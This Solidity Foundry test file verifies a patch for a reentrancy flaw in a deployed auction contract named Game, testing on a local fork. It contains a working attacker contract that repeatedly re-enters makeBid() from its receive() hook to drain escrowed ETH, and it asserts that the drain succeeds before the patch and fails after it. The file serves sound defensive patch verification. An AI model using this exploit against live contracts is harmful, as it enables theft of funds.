// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Game (Feb 2024) reentrancy.
//
// The fix (patch/fix.diff): makeBid() records the new bid (bidAddress, bidEther)
// BEFORE refunding the previous bidder, instead of after. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-02-Game_exp --match-path test/Game_patch.sol -vv

interface IGame {
    function newBidEtherMin() external view returns (uint256);
    function makeBid() external payable;
    function bidAddress() external view returns (address);
    function bidEther() external view returns (uint256);
}

IGame constant GAME = IGame(0x52d69c67536f55EfEfe02941868e5e762538dBD6);

/// The DeFiHackLabs attack from test/Game_exp.sol, moved into its own contract so it
/// can run against both versions.
contract GameAttacker {
    uint8 private reentrancyCalls;

    function run() external payable {
        uint256 bid = (address(this).balance * 49) / 100;
        GAME.makeBid{value: bid}();
        makeBadBid();
    }

    receive() external payable {
        if (reentrancyCalls <= 109) {
            ++reentrancyCalls;
            makeBadBid();
        }
    }

    function makeBadBid() internal {
        uint256 badBid = GAME.newBidEtherMin() + 1;
        GAME.makeBid{value: badBid}();
    }
}

contract GamePatchTest is Test {
    uint256 constant SEED = 0.6 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x52d69c67536f55efefe02941868e5e762538dbd6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_213_946);
        vm.label(address(GAME), "Game");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(GAME), code);
    }

    function _attack() internal returns (GameAttacker attacker, uint256 gameBefore, uint256 priorBid) {
        gameBefore = address(GAME).balance;
        priorBid = GAME.bidEther(); // the prior high bidder is legitimately refunded once
        attacker = new GameAttacker();
        vm.deal(address(this), SEED);
        attacker.run{value: SEED}();
    }

    /// Control: the unpatched contract is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsEscrow() public {
        (GameAttacker attacker, uint256 gameBefore,) = _attack();
        emit log_named_decimal_uint("vulnerable: attacker balance", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: Game lost", gameBefore - address(GAME).balance, 18);
        assertGt(address(attacker).balance, SEED + 30 ether, "vulnerable Game should be drained");
    }

    /// The patched contract: the same attack makes no profit and the escrow keeps its ETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (GameAttacker attacker, uint256 gameBefore, uint256 priorBid) = _attack();
        emit log_named_decimal_uint("patched: attacker balance", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: Game balance before", gameBefore, 18);
        emit log_named_decimal_uint("patched: Game balance after", address(GAME).balance, 18);
        assertLe(address(attacker).balance, SEED, "attacker must not profit");
        // Game only paid out the prior bidder's own refund; everything else stays.
        assertGe(address(GAME).balance + priorBid, gameBefore, "escrow must not be drained");
    }

    /// The patch keeps the auction working: outbidding refunds the previous bidder exactly once.
    function test_patched_outbidRefundsPreviousBidder() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.deal(alice, 1 ether);
        vm.deal(bob, 1 ether);

        vm.prank(alice);
        GAME.makeBid{value: 0.5 ether}();
        assertEq(GAME.bidAddress(), alice);
        assertEq(GAME.bidEther(), 0.5 ether);

        uint256 aliceBefore = alice.balance;
        vm.prank(bob);
        GAME.makeBid{value: 0.6 ether}();
        assertEq(GAME.bidAddress(), bob, "bob is the high bidder");
        assertEq(GAME.bidEther(), 0.6 ether, "bid recorded");
        assertEq(alice.balance, aliceBefore + 0.5 ether, "alice refunded her bid");

        vm.prank(alice);
        vm.expectRevert("bid is too low");
        GAME.makeBid{value: 0.01 ether}(); // 5% of 0.6 = 0.03 ETH minimum
    }
}
